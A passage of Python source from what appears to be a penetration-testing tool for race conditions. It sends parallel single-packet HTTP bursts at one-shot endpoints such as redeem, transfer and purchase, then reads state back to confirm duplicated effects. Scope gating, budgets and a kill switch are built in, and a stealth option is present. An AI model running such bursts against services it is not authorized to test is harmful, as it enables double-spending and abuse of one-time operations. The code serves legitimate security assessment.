        if _kill_switch(signals, args):
            signals["killed"] = True
            break
        try:
            auth_headers, _secrets = resolve_auth_headers(args, f"{origin_filter}{target['path']}")
            req = build_request(args, target, origin_filter, auth_headers)
        except Exception as exc:  # noqa: BLE001
            signals["errors"] += 1
            continue
        endpoint_url = f"{origin_filter}{req.path}"
        endpoints_out.append(f"{req.method} {req.path}")
        assets.append({"type": "race_target", "endpoint": endpoint_url, "method": req.method,
                       "source": target.get("source", "api_graph")})

        # Authorise the write under the shared egress policy (scope + write gating).
        try:
            egress.authorize(req, burst_cost=args.n)
        except Exception as exc:  # noqa: BLE001 - ExperimentError / RaceError
            signals.setdefault("skipped", []).append({"endpoint": endpoint_url, "reason": getattr(exc, "kind", "WRITE_BLOCKED")})
            continue

        read_path = args.read_path or _default_read_path(req.path)
        before_status, before_body = _readback(req, read_path, egress, plaintext=plaintext)
        before_state = extract_state(before_body, args.read_field) if before_status == 200 else None

        # Pace the burst against the shared broker (honours a cross-mission 429 cooldown),
        # then fire --n streams as one wave.
        try:
            egress.pace(args.n)
        except RaceError:
            continue
        burst_res = burst(req, args.n, tls_ctx=tls_ctx, protocol=args.protocol, plaintext=plaintext)
        signals["bursts"] += 1
        signals["attempts"] += 1
        statuses = [s for s in burst_res.get("statuses", []) if s is not None]
        err_count = sum(1 for s in statuses if s >= 500) + (0 if burst_res["protocol"] != "none" else args.n)
        signals["errors"] += err_count
        if burst_res.get("responses"):
            for r in burst_res["responses"][:1]:
                egress.note_status(r.get("status"))

        after_status, after_body = _readback(req, read_path, egress, plaintext=plaintext)
        after_state = extract_state(after_body, args.read_field) if after_status == 200 else None

        idem = _detect_idempotency(args, req, egress, plaintext)
        readback_confirmed = before_status == 200 and after_status == 200 and before_state is not None and after_state is not None
        applications = int(round(after_state - before_state)) if readback_confirmed else 0
        won = readback_confirmed and applications > 1

        evidence_ids: list[str] = []
        if args.mission_dir and args.mission_id:
            evidence_ids = [store_burst(args, run_id, req, burst_res, {"before": before_state, "after": after_state,
                                                                       "read_path": read_path})] if store else []
        protocol = burst_res.get("protocol", "none")
        signals.setdefault("per_endpoint", []).append({
            "endpoint": endpoint_url, "protocol": protocol, "applications": applications,
            "before_state": before_state, "after_state": after_state, "readback_confirmed": readback_confirmed,
            "statuses": statuses[:10], "stream_count": burst_res.get("streams_opened", 0), "race_won": won,
            "idempotency_supported": idem,
        })
        if won:
            severity = "CRITICAL" if idem is False else "HIGH"
            candidates.append(CandidateFinding(
                endpoint=endpoint_url, method=req.method, protocol=protocol, stream_count=args.n,
                applications=applications, before_state=before_state, after_state=after_state,
                readback_confirmed=True, idempotency_supported=bool(idem), run_id=run_id, statuses=statuses,
                proof_summary=(f"{req.method} {req.path}: {args.n}-stream single-packet burst over {protocol} committed "
                               f"{applications} applications of a one-shot operation (state {before_state} -> {after_state}); "
                               f"expected exactly 1. Read-back GET {read_path} confirmed the overflow."),
                severity=severity, evidence_ids=evidence_ids,
                evidence_tokens=[f"{before_state}->{after_state}", f"applications={applications}", protocol],
            ).to_dict())

    signals["budget"] = {"used_requests": budget.used, "elapsed_s": round(time.monotonic() - budget.started, 3),
                         "exhausted": budget.exhausted, **signals.get("budget", {})}
    error_rate = signals["errors"] / max(1, signals["attempts"] * max(1, args.n))
    signals["error_rate"] = round(error_rate, 3)
    return {"endpoints": endpoints_out, "params": [], "assets": assets, "candidate_findings": candidates, "signals": signals}


def _default_read_path(path: str) -> str:
    """Best-effort read-back endpoint for a state-changing path."""
    stripped = path.rstrip("/")
    low = stripped.lower()
    for verb in ("/redeem", "/claim", "/apply", "/vote", "/invite", "/transfer", "/upgrade", "/reset", "/credit", "/purchase", "/checkout", "/use"):
        if low.endswith(verb):
            base = stripped[:len(stripped) - len(verb)]
            return f"{base}/usage" if base else "/usage"
    return stripped + "/state"


def _detect_idempotency(args, req: Request, egress: Egress, plaintext: bool) -> bool | None:
    """Send two sequential requests sharing an Idempotency-Key; if the second is deduplicated
    (409/422/425 or identical non-write), the server supports idempotency (a known race defeater).
    Returns None if not testable."""
    if not args.probe_idempotency or not args.allow_write:
        return None
    key = uuid.uuid4().hex
    req2 = Request(req.method, req.scheme, req.host, req.port, req.path,
                   list(req.headers) + [("Idempotency-Key", key)], req.body)
    try:
        egress.authorize(req2)
    except Exception:  # noqa: BLE001
        return None
    r1 = burst(req2, 1, tls_ctx=_tls_ctx_for(req2), protocol="auto", plaintext=plaintext)
    r2 = burst(req2, 1, tls_ctx=_tls_ctx_for(req2), protocol="auto", plaintext=plaintext)
    if not r1["responses"] or not r2["responses"]:
        return None
    s2 = r2["responses"][0].get("status")
    return s2 in (409, 422, 425)


def store_burst(args, run_id: str, req: Request, burst_res: dict, oracle: dict) -> str | None:
    try:
        from harness.tools.http_repeater import atomic_json

        rid = uuid.uuid4().hex
        base = Path(args.mission_dir).resolve() / "artifacts" / "races"
        payload = {"run_id": run_id, "replay_id": rid, "source": "race_engine", "method": req.method,
                   "url": req.url, "protocol": burst_res.get("protocol"), "streams": burst_res.get("streams_opened"),
                   "statuses": burst_res.get("statuses", [])[:64], "elapsed_ms": burst_res.get("elapsed_ms"),
                   "oracle": oracle}
        atomic_json(base / f"{rid}.json", payload)
        return rid
    except Exception:  # noqa: BLE001
        return None


def _kill_switch(signals: dict, args) -> bool:
    attempts = signals.get("attempts", 0)
    if attempts < 2:
        return False
    n = max(1, args.n)
    rate = signals.get("errors", 0) / max(1, attempts * n)
    return rate > args.kill_error_rate


def status_mode(args, egress: Egress) -> dict[str, Any]:
    base = Path(args.mission_dir).resolve() / "artifacts" / "races" if args.mission_dir else None
    rows: list[dict[str, Any]] = []
    if base and base.exists():
        for path in sorted(base.glob("*.json"))[-50:]:
            try:
                rows.append(json.loads(path.read_text()))
            except (ValueError, OSError):
                continue
    return {"endpoints": [], "params": [], "assets": [], "candidate_findings": [],
            "signals": {"mode": "status", "h2_available": _H2_AVAILABLE, "stored_bursts": len(rows),
                        "recent": rows[-10:]}}


def recheck_mode(args, egress: Egress) -> dict[str, Any]:
    # Reconfirm previously flagged endpoints: read-back + one confirming burst, same oracle rules.
    result = run_mode(args, egress)
    result["signals"]["mode"] = "recheck"
    return result


def build_parser() -> argparse.ArgumentParser:
    parser = argparse.ArgumentParser(description=__doc__, formatter_class=argparse.RawDescriptionHelpFormatter)
    parser.add_argument("--mode", choices=["run", "status", "recheck"], default="run")
    parser.add_argument("--n", type=int, default=DEFAULT_N, help=f"concurrent streams per burst ({MIN_N}-{MAX_N})")
    parser.add_argument("--protocol", choices=["auto", "h2", "h1", "h1.1"], default="auto")
    parser.add_argument("--scheme", default="https", choices=["http", "https"])
    parser.add_argument("--method", default=None, help="override method for --endpoints")
    parser.add_argument("--endpoints", default=None, help="comma-separated paths or URLs (overrides api_graph)")
    parser.add_argument("--read-path", default=None, help="read-back GET path for the state oracle")
    parser.add_argument("--read-field", default=None, help="JSON field carrying the one-shot counter")
    parser.add_argument("--data", default=None, help="request body for --endpoints")
    parser.add_argument("--auth-slot", default=None, help="sessions.json account slot")
    parser.add_argument("--allow-write", action="store_true")
    parser.add_argument("--stealth", action="store_true")
    parser.add_argument("--idempotency-key", action="store_true", help="attach a unique Idempotency-Key to burst requests")
    parser.add_argument("--probe-idempotency", action="store_true", help="actively probe Idempotency-Key support")
    parser.add_argument("--max-requests", type=int, default=DEFAULT_MAX_REQUESTS)
    parser.add_argument("--budget-s", type=float, default=DEFAULT_BUDGET_S)
    parser.add_argument("--kill-error-rate", type=float, default=DEFAULT_KILL_ERROR_RATE)
    parser.add_argument("--mission-dir", default=None)
    parser.add_argument("--mission-id", default=None)
    parser.add_argument("target", nargs="?", default="")
    return parser


def main(argv: list[str] | None = None) -> int:
    parser = build_parser()
    args = parser.parse_args(argv)
    args.n = max(MIN_N, min(MAX_N, args.n))
    result: dict[str, Any] = {"endpoints": [], "params": [], "assets": [], "candidate_findings": [], "signals": {}}
    exit_code = 0
    try:
        egress = wire_egress(args)
        if args.mode == "status":
            result = status_mode(args, egress)
        elif args.mode == "recheck":
            result = recheck_mode(args, egress)
        else:
            if not args.target:
                raise RaceError("NO_TARGET")
            result = run_mode(args, egress)
        if egress.service is not None:
            try:
                egress.service.close()
            except Exception:  # noqa: BLE001
                pass
        result.setdefault("signals", {})["h2_available"] = _H2_AVAILABLE
    except RaceError as exc:
        result = {"endpoints": [], "params": [], "assets": [], "candidate_findings": [],
                  "signals": {"error_kind": exc.kind, "mode": args.mode, "h2_available": _H2_AVAILABLE}}
        exit_code = 2 if exc.kind == "INTEGRATION_UNAVAILABLE" else 1
    except Exception as exc:  # noqa: BLE001 - top-level guard: never emit a non-JSON trace
        result = {"endpoints": [], "params": [], "assets": [], "candidate_findings": [],
                  "signals": {"error_kind": type(exc).__name__, "mode": args.mode, "h2_available": _H2_AVAILABLE}}
        exit_code = 1
    print(json.dumps(result, indent=2))
    return exit_code


if __name__ == "__main__":
    raise SystemExit(main())
